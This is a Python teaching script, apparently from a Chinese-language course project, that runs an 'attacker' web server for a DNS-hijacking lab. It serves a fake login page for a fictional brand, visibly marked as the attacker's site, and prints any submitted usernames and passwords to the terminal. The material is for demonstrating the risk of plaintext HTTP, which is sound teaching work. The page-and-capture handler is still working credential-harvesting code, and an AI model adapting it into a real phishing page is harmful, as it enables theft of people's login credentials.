#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
evil_web.py — 攻擊者端示範 web server(課程專題 / 隔離實驗網段專用)

搭配 DNS 劫持:victim 把某網址解析到攻擊者,連過來就看到這一頁。
- GET  /        回一個「明顯標示為攻擊者伺服器」的虛構 DEMO 登入頁
- POST /login   把收到的帳號密碼以明文印在終端機(示範 HTTP 明文外洩)

重要:這不是任何真實品牌的仿冒頁,而是明確標示的教學用虛構示範(品牌 ExampleChat)。
      僅限自己的隔離實驗 VM 使用。

HTTP :  sudo python3 evil_web.py --port 80
HTTPS:  先產自簽憑證(見下),再 sudo python3 evil_web.py --port 443 --tls cert.pem key.pem
"""
import argparse
import datetime
import socket
import ssl
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs

PAGE = """<!doctype html><html lang="zh-Hant"><head><meta charset="utf-8">
<title>DEMO 登入頁(攻擊者伺服器)</title></head>
<body style="font-family:sans-serif;max-width:540px;margin:40px auto;line-height:1.6">
<div style="background:#b00020;color:#fff;padding:14px;border-radius:8px">
  ⚠ 這是<strong>攻擊者的伺服器</strong>(教學 DEMO,虛構網站 ExampleChat)。<br>
  你以為連到的網站,其實是我。若這是真的釣魚頁,你下面輸入的密碼就會被我偷走。
</div>
<h2>ExampleChat 登入(示範用假頁)</h2>
<form method="POST" action="/login">
  <p>帳號:<input name="user"></p>
  <p>密碼:<input name="pass" type="password"></p>
  <button type="submit">登入</button>
</form>
</body></html>"""

CAPTURED = """<!doctype html><meta charset="utf-8">
<body style="font-family:sans-serif;max-width:540px;margin:40px auto;line-height:1.6">
<div style="background:#b00020;color:#fff;padding:14px;border-radius:8px">
你剛剛送出的帳號密碼,已被攻擊者以<strong>明文</strong>攔截。這就是 HTTP(無加密)的風險。
</div></body>"""


class Handler(BaseHTTPRequestHandler):
    def _send(self, body, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(body.encode("utf-8"))

    def do_GET(self):
        self._send(PAGE)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(n).decode("utf-8", "replace")
        q = parse_qs(data)
        user = q.get("user", [""])[0]
        pw = q.get("pass", [""])[0]
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        print(f"\n[{ts}] *** 攔截到明文帳密 ***  來源={self.client_address[0]}  "
              f"帳號={user!r}  密碼={pw!r}\n", flush=True)
        self._send(CAPTURED)

    def log_message(self, *a):
        pass  # 不印預設存取 log,保持畫面乾淨


class HTTPServerV6(HTTPServer):
    address_family = socket.AF_INET6  # 監聽 IPv6


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--tls", nargs=2, metavar=("CERT", "KEY"), default=None)
    args = ap.parse_args()

    httpd = HTTPServerV6(("::", args.port), Handler)
    scheme = "http"
    if args.tls:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.tls[0], args.tls[1])
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        scheme = "https"

    print(f"[*] 攻擊者 web server 啟動:{scheme}  port {args.port}(Ctrl-C 停)")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] 停止。")


if __name__ == "__main__":
    main()
